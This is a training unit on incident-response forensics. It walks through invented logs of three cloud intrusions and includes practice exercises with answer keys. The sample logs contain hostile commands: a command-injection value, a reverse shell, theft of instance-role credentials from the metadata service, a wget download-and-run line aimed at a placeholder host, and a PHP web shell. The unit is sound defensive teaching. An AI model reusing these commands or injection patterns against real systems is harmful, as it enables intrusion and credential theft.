## Rehearsal A: Timeline and Root Cause

> **[Unverified] This label covers the whole unit.** All logs, names, addresses and numbers in the scenarios are invented for practice and simplified. Conclusions drawn from them are inferences about those invented cases. Statements about real products carry a citation where I checked a source; treat the others as unverified.

### Advance Organizer

**Goal.** Given a pile of logs you have never seen, you will say:

- how the attacker got in (the **entry point**)
- why that worked (the **root cause**)
- what they touched (the **scope**)
- how sure you are of each

**When to use this procedure.** Use it when you have an alert or a suspicion, logs from several places, and no vendor playbook.

**What you need first.**

| Prerequisite | One-sentence refresher |
| --- | --- |
| Cold triage of an unseen dump | List your sources, the time span each covers and its data quality before reading events. |
| One timeline from three raw sources | Convert every record to one UTC clock and keep a pointer back to each raw record. |

**Terms you will meet in the logs.**

| Term | Plain meaning |
| --- | --- |
| `execve` record | A process started a program, with these arguments. |
| `auid` | The login ID that follows a process; "unset" means no login created it. |
| Instance metadata service | A local address where a cloud virtual machine fetches its role's temporary keys. |
| Flow record | Who connected to whom, for how long, and how many bytes. |

**Two new tools.**

- **Affected-entity list:** a table of every host, account, key and data store the attacker touched or could have used, each with a status and its evidence.
- **Dwell-time estimate:** how long the attacker was active before you noticed. Mandiant describes dwell time as the period from compromise to detection. [cloud.google.com](https://cloud.google.com/blog/topics/threat-intelligence/m-trends-2024?hl=en)

**Three confidence grades used here.**

| Grade | Meaning |
| --- | --- |
| **Confirmed** | A record directly shows it. |
| **Probable** | Several records fit together, but none shows the act itself. |
| **Possible** | It fits, but another explanation is still open. |

---

> [!question] Entry Prediction  
> An alert arrives on 23 December: a web server's cloud role tried to create a new user and was **denied**. The source address is outside your company. A responder blocks that address and closes the ticket as "attack failed."
>
> Name two things this response is likely to miss.

> [!check]- Answer & Why
>
> - **Earlier successful actions.** A denied call shows the attacker hit one limit. It says nothing about what they were allowed to do before.
> - **The way in.** Whoever made the call holds keys for your server's role. Until you know how they got the keys, they can get new ones from a new address.
>
> The newest suspicious event is where you happened to *notice*. It is often neither the most damaging event nor the earliest.

---

### Conceptual Why + Worked Example

#### The idea in one picture

Think of a water stain on a ceiling. The stain is where you noticed the problem. You follow the water **back** to the broken pipe, then follow it **forward** to every other room it reached.

An investigation has the same two directions:

- **Backward trace:** from something you saw, to what caused it, until you reach outside input.
- **Forward trace:** from each thing you found on the way, to everything it caused.

#### The dump

This has the intrusion shape you have met before: web service, then reverse shell (a shell the server opens *outward* to the attacker), then stolen instance credentials.

```text
WEB ACCESS LOG (web-01 clock)
W1  12-20 02:10:04  203.0.113.50  GET /thumbnail?name=a.png%3Bid          200
W2  12-20 02:14:08  203.0.113.50  GET /thumbnail?name=[long value, cut]   504

HOST AUDIT (web-01 clock)        pid 902 = the web app server, user www-data (uid 33)
H1  12-20 02:10:04  pid 4411 ppid 902  uid 33 auid unset  sh -c [hex, decoded in Step 5]
H2  12-20 02:10:04  pid 4413 ppid 4411  /usr/bin/id
H3  12-20 02:14:08  pid 4502 ppid 4500 (sh, child of 902)  bash -i
H4  12-20 02:14:09  pid 4502  connect 203.0.113.50:443
H5  12-20 02:16:30  child of 4502: curl http://169.254.169.254/.../security-credentials/web-app-role
H6  12-20 02:24:44  child of 4502: crontab /tmp/.u
H7  12-21 23:30:04  cron -> sh -> bash, connect 203.0.113.99:443   auid 33
H8  12-21 23:31:24  child of that bash: curl (same metadata address)
H9  12-23 09:05:04  cron -> sh -> bash, connect 203.0.113.99:443   auid 33
H10 12-23 09:06:14  child of that bash: curl (same metadata address)

NETWORK FLOWS (collector clock)
N1  12-20 02:14:05  web-01 -> 203.0.113.50:443  41 min, 18 KB out, no TLS handshake
N2  12-21 23:30:00  web-01 -> 203.0.113.99:443  25 min, 6 KB out
N3  12-23 09:05:00  web-01 -> 203.0.113.99:443  3 KB out

CLOUD API AUDIT (provider clock)  identity: assumed-role/web-app-role/i-0a1b2c
C1  12-20 02:19:12  GetCallerIdentity        key K1  from 203.0.113.50
C2  12-20 02:20:05  ListBuckets              key K1  from 203.0.113.50
C3  12-21 23:40-23:52  GetObject x1,180 on acme-customer-exports, 2.4 GB  key K2  from .99
C4  12-23 09:08:00  CreateUser AccessDenied  key K3  from 203.0.113.99

OTHER
S1  sshd on web-01: 4,000 failed logins, 0 successes
B1  30-day baseline: web-app-role calls came only from 198.51.100.7 (web-01's public address)
A1  Alert on C4 delivered 12-23 09:14:00
```

#### Step 1: Put everything on one clock

*Why:* a cause must come before its effect. A wrong clock can reverse the two.

H4 (host) and N1 (collector) describe the **same connection**. The host says 02:14:09 and the collector says 02:14:05. So web-01 runs **4 seconds fast**.

Subtract 4 seconds from every web-01 record, both web and audit. This example takes the collector and cloud provider clocks as agreeing. In a real case, check that with another matched pair.

#### Step 2: Choose an anchor

*Why:* you need one solid record with many **pivot keys** (values you can search for elsewhere).

C4 is a usable anchor. It has a session name, a key ID and a source address. AWS instance role sessions carry a session identifier matching an instance id, so C4 points to one machine. [elastic](https://www.elastic.co/guide/en/security/current/prebuilt-rule-8-19-23-aws-ec2-role-getcalleridentity-from-new-source-as-organization.html)

C4 is your **starting point**, not your conclusion.

#### Step 3: Trace backward

| From | To | Pivot | Link |
| --- | --- | --- | --- |
| C4 cloud call | web-01 | instance ID in session name | Strong |
| C4 source `.99` | N3 and H9 shell | same outside address, 3 minutes apart | Probable theft of key via H10 |
| H9 shell | cron | parent process (ancestry walk) | Strong |
| cron job | H6 `crontab` install | same user's crontab | Probable (contents not collected) |
| H6 | bash pid 4502 | parent process | Strong |
| pid 4502 | app server pid 902 | ancestry | Strong |
| pid 902 child | web request W2 | 0-second gap, same server | Strong with W1/H1 (Step 5) |

**Stop rule:** stop when you reach input from outside *and* can say why it had that effect.

Note the `auid` values. The web shells show "unset" because a background service started them. The cron shells show 33 because cron commonly sets up a session for the crontab's owner. Neither is a person logging in.

> [!question] Checkpoint 1  
> Why is it not enough to stop the backward trace at "cron started the shell"?

> [!check]- Answer & Why  
> Cron only explains how the shell **restarted**. Something had to create the cron job. Cron is persistence (a way to come back), and a way to come back is installed *after* getting in. Stopping there would leave the web flaw open.

#### Step 4: Trace forward from every node

*Why:* the backward trace gives one path. The damage is often on side branches.

```mermaid
flowchart TD
    W1["W1 web request from .50<br/>20th 02:10:00"] -->|same string in arguments| H1["sh -c under app server"]
    W1 -->|same client| W2["W2 second request"]
    W2 --> SH["bash pid 4502<br/>connects to .50"]
    SH --> M1["metadata request"]
    M1 -.->|probable| K1["K1 used from .50<br/>ListBuckets"]
    SH --> CR["crontab installed"]
    CR --> S2["cron shell 21st<br/>connects to .99"]
    S2 -.->|probable| K2["K2: 1,180 objects read"]
    CR --> S3["cron shell 23rd"]
    S3 -.->|probable| K3["K3: CreateUser denied<br/>ALERT"]
```

Solid arrows are direct links. Dotted arrows are **Probable**: no record shows the key itself leaving the server.

The largest harm is **C3**, about 33 hours before the alert. The 2.4 GB never passed through web-01. The attacker's machine asked the storage service directly. So web-01's small outbound byte counts **do not** rule out data theft.

#### Step 5: Separate root cause from entry point

Here is the raw form of H1:

```text
type=SYSCALL msg=audit(1797732604.112:8811): syscall=59 ppid=902 pid=4411 auid=4294967295 uid=33 exe="/usr/bin/dash"
type=EXECVE  msg=audit(1797732604.112:8811): argc=3 a0="sh" a1="-c" a2=636F6E7665727420696E2E706E67206F75742F612E706E673B6964
```

The shared serial `8811` says these two lines are one event. `4294967295` is how "unset" appears. `a2` is hex-encoded, two characters per byte:

| Hex | `636F6E76657274` | `20` | `696E2E706E67` | `20` | `6F75742F612E706E67` | `3B` | `6964` |
| --- | --- | --- | --- | --- | --- | --- | --- |
| Text | `convert` | space | `in.png` | space | `out/a.png` | `;` | `id` |

The app pasted the visitor's `name` value into a shell command. To a shell, `;` means "now run another command." So `id` ran.

| Question | Answer | Grade |
| --- | --- | --- |
| Entry point | Request W1 to `/thumbnail` | Confirmed |
| Root cause | The app puts visitor input into a shell command (**command injection**) | Confirmed behaviour; faulty code line not collected |
| Contributing conditions | Role could read customer exports from any address; web host could connect anywhere; `www-data` could schedule jobs | Confirmed by C3, N1, H6 |

Blocking `.50` or `.99` removes none of these. The attacker already changed address once.

The record field `ec2RoleDelivery` can show how keys were fetched; AWS reads a value of 1.0 as credentials obtained via IMDSv1, the older token-free method. [Inference] Requiring the newer token method alone would not have stopped this case, because the attacker could run commands on the server and request a token too. [aws.amazon.com](https://aws.amazon.com/blogs/security/incident-response-guide-for-aws-cloudtrail-investigations-part-2/?tag=macmyths0d-20)

#### Step 6: Try to break your own story

*Why:* the first story that fits is easy to believe. For each rival, run a query that **could** disprove something.

| Rival explanation | Disconfirming query | Result |
| --- | --- | --- |
| Entry by SSH password guessing | Any successful login? Any login session in the chain? | None. Rejected within log coverage. |
| Legitimate admin used the keys | Are `.50` and `.99` in the baseline or a change ticket? Do they match shell destinations? | Never seen, no ticket in dump, they match. Rejected. |
| Entry earlier than W1 | Any odd `name` values or calls from unknown addresses since the feature shipped on 12-17 16:00? | Web log searched: none found. |

S1 is loud, with 4,000 lines, and leads nowhere. Volume is not relevance.

#### Step 7: Write the timeline and the gaps

| UTC (corrected) | Actor → action → target | Grade | Source |
| --- | --- | --- | --- |
| 20th 02:10:00 | `.50` injects `id` through `/thumbnail` | Confirmed | W1, H1, H2 |
| 20th 02:14:05 | web-01 opens shell to `.50` | Confirmed | H3, H4, N1 |
| 20th 02:16:26 | Shell requests role keys | Confirmed request | H5 |
| 20th 02:19–02:20 | K1 lists buckets from `.50` | Confirmed use, Probable theft path | C1, C2 |
| 20th 02:24:40 | Cron job installed | Confirmed | H6 |
| 21st 23:30 | Cron reopens shell, now to `.99` | Confirmed | H7, N2 |
| 21st 23:40–23:52 | 1,180 customer objects read | Confirmed | C3 |
| 23rd 09:08:00 | CreateUser denied | Confirmed | C4 |

**Gap statements** say what you cannot see and what would close it:

- Crontab contents are not in the dump. Collect the file.
- Keys K1–K3 have no issuance record here. The key theft link stays Probable.
- AWS trails do not log data events (object-level actions) by default. They were on for the customer bucket in this scenario. Check every other bucket before saying it was not read. [aws.amazon.com](https://docs.aws.amazon.com/awscloudtrail/latest/userguide/logging-data-events-with-cloudtrail.html?tag=techyorker00-20)
- Flow records show no content. You do not know what was typed into the shells.

#### Step 8: Build the affected-entity list

*Why:* the timeline is ordered by **time**. Whoever contains the incident needs it ordered by **thing**.

| Entity | Status | Evidence |
| --- | --- | --- |
| web-01 | Compromised | H1–H10 |
| `www-data` account and its crontab | Compromised, holds persistence | H1, H6, H7 |
| `web-app-role` keys K1–K3 | Used from outside | C1–C4 |
| `acme-customer-exports` | Read: 1,180 objects | C3 |
| Other buckets | Names exposed; reads **unknown** | C2, gap above |
| New cloud user | This creation attempt failed; other identity changes need a search | C4 |
| Other hosts | No flows to `.50` or `.99` found, within flow coverage | flow search |

"Unknown" is a valid status. Leaving an entity off the list reads as "safe."

#### Step 9: Estimate dwell time

- First evidenced attacker activity: 20th 02:10:00.
- Detection: 23rd 09:14:00, when the alert was **delivered**, not when C4 happened.
- From 20th 02:10 to 23rd 02:10 is 72 hours. Add 7 h 04 min.

$$
\text{dwell} \ge 79\text{ h }04\text{ min}
$$

Write "**at least**," because earlier activity could be outside your logs. An upper limit needs an extra condition: *if* this flaw was the only way in, it cannot predate the 12-17 16:00 release, giving at most 137 h 14 min.

---

### Faded Example

A second intrusion. Steps with blanks are yours.

```text
APP    (host clock)  12-18 14:01:57  192.0.2.44 POST /api/import, serialized object in body, 500
AUDIT  (host clock)  14:01:58  pid 810 ppid 700 (java) uid 998 auid unset
                               sh -c "wget http://192.0.2.44/k -O /tmp/.k; chmod +x /tmp/.k; /tmp/.k"
AUDIT                14:01:59  pid 815 ppid 810  exe=/tmp/.k  comm="kworker"
AUDIT                14:02:03  pid 815 connect 192.0.2.44:8080
AUDIT                14:05:11  pid 830 ppid 815  curl metadata address for api-role
FLOW   (collector)   14:02:10  api-02 -> 192.0.2.44:8080
CLOUD  (provider)    14:09:40  GetSecretValue prod/db, api-role/i-0bbb, from 192.0.2.44, success
DNS    (collector)   from 14:03 to 12-22: thousands of TXT queries, long random names under t.cdn-stats.example
ALERT                12-22 16:02:04  unusual count of unique subdomains from api-02
```

("Serialized object" means program data packed into bytes. Rebuilding it unsafely can make a program run code.)

> [!question] Fill the blanks
>
> 1. web-host clock correction: ______
> 2. Backward trace from the DNS alert to outside input (assume DNS logs tie the queries to pid 815): ______
> 3. Entry point and grade: ______ Root cause and grade: ______
> 4. Status of the `prod/db` secret: ______ Status of the database itself: ______
> 5. Dwell-time estimate: ______
> 6. The process calls itself `kworker`. Which field do you trust instead, and why?

> [!check]- Answer & Why
>
> 1. **Add 7 seconds.** The same connection is 14:02:03 on the host and 14:02:10 at the collector, so the host is slow.
> 2. DNS queries → pid 815 (`/tmp/.k`) → pid 810 (shell that downloaded it) → java pid 700 → the `/api/import` request. Each process hop is a parent link.
> 3. Entry: the `POST /api/import` request, **Probable**, since the link to the java child is a 1-second gap plus the matching outside address. Root cause: unsafe rebuilding of request data, **Possible to Probable**. No record shows the object causing the command. The code, the library versions or a reproduction on an isolated copy would settle it. This is weaker than the first case, where the request text reappeared in the arguments.
> 4. Secret: **read** (Confirmed). Database: **exposed, use unknown**, because no database logs are in the dump. Reading a password is not proof of logging in with it.
> 5. Corrected first activity is 14:02:04 on the 18th. To 16:02:04 on the 22nd is **at least 98 hours**.
> 6. The executable path `/tmp/.k`. A process can choose its own `comm` name.

---

### Boundary Conditions & Failure Modes

| When | What breaks | What to do |
| --- | --- | --- |
| Logs deleted, dropped under load, or never collected | "No record" looks like "did not happen" | Write a gap statement and lower the grade. |
| Gap between events is smaller than clock error | Order cannot be established | State the uncertainty window. Do not pick the convenient order. |
| Events arrive late in the log pipeline | Sorting by arrival time scrambles cause and effect | Sort by event time; note delivery delay separately. |
| Many hosts share one outbound address | A cloud source address does not identify a machine | Pivot on instance ID, key ID or session name. |
| Orphaned processes get a new parent | Ancestry walk ends too early | Use earlier process-start records. |
| You add more log sources without a common schema and baseline | More rows, more coincidental matches | Add a source to answer a stated question. |
| Your pivot query is too broad | Benign hits bury real ones: 2 real in 200 matches is 1% precision | Join on stronger keys and compare to the baseline. |
| Two separate attackers | One story absorbs unrelated events | Require a link for every hop; allow two chains. |

**Acting before you finish.** A complete timeline is not required before containment starts. [Inference] Killing or wiping web-01 as the first move would be a poor choice here: it can destroy memory and live connections, and it does nothing to keys already held outside. Capture volatile evidence, then isolate and cut off credentials in dependency order.

---

### Exit Check (Unassisted Problem & Transfer)

> [!question] Unassisted problem  
> On 23 December at 09:00 you are paged for failed SSH logins. At 09:40, while looking, you notice record C1. All clocks agree within 1 second.
>
> 
>
```text
W1 12-21 03:00:10 192.0.2.80 POST /upload file=avatar.php 200
W2 12-21 03:00:40 192.0.2.80 GET /uploads/avatar.php?c=whoami 200
H1 12-21 03:00:40 pid 2210 ppid 650 (php-fpm) uid 33 auid unset  sh -c whoami
H2 12-21 03:03:00 child of a shell under 650: curl metadata address for files-role
C1 12-21 03:06:00 GetCallerIdentity files-role/i-0ccc from 192.0.2.80
C2 12-21 03:07:00 DescribeInstances AccessDenied from 192.0.2.80
C3 12-21 03:10:00 ListBuckets from 192.0.2.80
P  files-role may read bucket acme-invoices; object-level logging is off
S  12-23 08:50-09:00 sshd: 3,000 failed logins, 0 successes
```
>
> Produce: anchor, entry point, root cause, graded affected-entity list, dwell estimate, and one gap statement.

> [!check]- Answer & Why  
> **Anchor:** C1. It has an instance ID and an outside address. The SSH page is noise: newest and loudest, with no successful login and no link to the chain.
>
> **Entry point:** W1, the upload of `avatar.php`. **Confirmed**, since W2 and H1 show that file being run.
>
> **Root cause:** the upload feature accepts program files and stores them where the server will execute them. The behaviour is **Confirmed**; the faulty code is not in the dump.
>
| Entity | Status |
| --- | --- |
| Host and `www-data` | Compromised |
| `avatar.php` | Attacker's file; preserve and hash it before removal |
| `files-role` keys | Used from outside (theft path via H2 is Probable) |
| Instance inventory | Attempted, denied |
| Bucket names | Exposed by ListBuckets |
| `acme-invoices` | Readable by the role; actual reads **unknown** |
| SSH accounts | No successful login found in this window |
>
> **Dwell:** 03:00:10 on the 21st to 09:40:10 on the 23rd is **at least 54 h 40 min**. It ends when the *intrusion* was noticed, not at the unrelated 09:00 page.
>
> **Gap:** object-level logging was off, so these logs cannot show whether invoices were read. Look for another record, such as storage access logs, if any exist. Also check the host for persistence.

> [!question] Transfer: no web server, no process tree
>
> 
>
```text
C1 12-19 18:00 GetCallerIdentity  user deploy-bot, long-term key L1, from 203.0.113.200
C2 12-19 18:02 ListUsers          key L1, same address
C3 12-22 11:00 CreateAccessKey    by L1, for user backup, returns key L2
C4 12-24 07:00 RunInstances x20   user backup, key L2, same address
B  90-day baseline: deploy-bot used only from 198.51.100.40 (the build server)
A  12-24 07:05 alert: spike in new instances
```
>
> Give the entry point, root cause, affected entities and dwell time. Then say what is wrong with "terminate the 20 instances and close."

> [!check]- Answer & Why  
> **Entry point:** first evidenced outside use of L1 at 18:00 on the 19th (**Confirmed** use).
>
> **Root cause:** **unknown.** The dump shows a key in outside hands, not how it got there. Do not fill in "leaked in a code repository." To find out, search where L1 was stored: code history, build logs and developer machines. A contributing condition is visible: `deploy-bot` was allowed to create keys for other users.
>
> **Affected:** L1 and `deploy-bot` (compromised); `backup` and L2 (attacker-created access); the 20 instances; the user list (exposed).
>
> **Dwell:** 18:00 on the 19th to 07:05 on the 24th is **at least 109 h 05 min**.
>
> **What is wrong:** the newest event is under a *different user*. The key link in C3 connects L2 back to L1. Terminating instances leaves both keys working, so the attacker can start more.
>
> The method transfers: the pivot changed from parent process to **issued key**, but you still traced back to outside input and forward to every effect.

---

### Retention Anchors

**Decision triggers**

| When you see | Do this |
| --- | --- |
| A fresh alert | Treat it as an anchor, then trace backward. |
| A denied call | Search for what **succeeded** earlier with that identity. |
| A new outside address | Pivot on key and instance ID, since addresses change. |
| A scheduled job or new key | Ask who created it, and when. |
| A loud burst of events | Check whether it links to the chain at all. |

**Invariants**

- One clock before any ordering.
- Entry point = *where* they came in. Root cause = *why* it worked.
- Every claim has a grade and a record pointer.
- Every entity has a status, including **unknown**.
- Dwell time is "at least," ending at detection.

**Error traps**

- "Newest is most important."
- "Blocked the address, so it's over."
- "Few bytes left the host, so no data was taken."
- "No log of a read, so nothing was read."
- "Credentials were read, so the database was breached."

**What carries forward:** the chain you built (web server starts a shell, the shell reaches for keys, the keys appear outside) is the raw material for a detection rule based on behaviour that is harder to change than an address.
